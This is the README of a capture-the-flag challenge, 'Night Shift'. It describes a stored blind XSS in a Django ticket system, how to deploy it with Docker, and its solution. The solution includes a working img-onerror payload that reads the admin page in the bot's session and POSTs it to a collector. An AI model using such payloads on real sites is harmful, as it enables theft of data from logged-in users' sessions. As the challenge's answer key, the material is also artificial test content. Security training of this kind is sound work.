# Name: Night Shift

## Description

The night shift of Night Shift Support promises to read every ticket.
You cannot log in as an administrator, but someone with the right access will read your message.
Get the flag from the admin dashboard.

Hint: you will not see what your payload does, so find a way to make it report back.
The challenge provides a per-player collector at `/c/<id>` (shown on the main page), and you can read what it received at `/c/<id>/view`.

The admin cookie is `HttpOnly`, so stealing it will not help you.

Score: 100

## Vulnerability

Stored (blind) XSS.
The ticket message is rendered with `|safe` on the admin ticket page, so any HTML or JavaScript in it executes in the browser of the admin bot.
The flag is shown only on `/admin/`, which requires an `HttpOnly` admin cookie.
The payload must read `/admin/` from inside the admin's session and send the page content to your collector at `/c/<id>`.

## Exploit

Note your collector path `/c/<id>` on the main page, then submit a ticket with a message like:

```html
<img src=x onerror="fetch('/admin/').then(r=>r.text()).then(t=>fetch('/c/<id>',{method:'POST',body:t}))">
```

Wait up to about 10 seconds for the bot, then open `/c/<id>/view` and look for the flag.

Script in `./sol/solution.sh`.

## Environment

Django app with a headless Chromium admin bot (Playwright), deployed as a Docker container using files in `deploy/`.
The bot runs as a non-root `ctf` user and only talks to the application itself; external HTTP and WebSocket requests are blocked.
The image needs about 1 GiB of memory.

## Deploy

From `deploy/`, build and run the container on port `30028`:

```bash
cd deploy
make build
make run
```

The challenge is then available at `http://localhost:30028/`.

To stop the container:

```bash
make stop
```
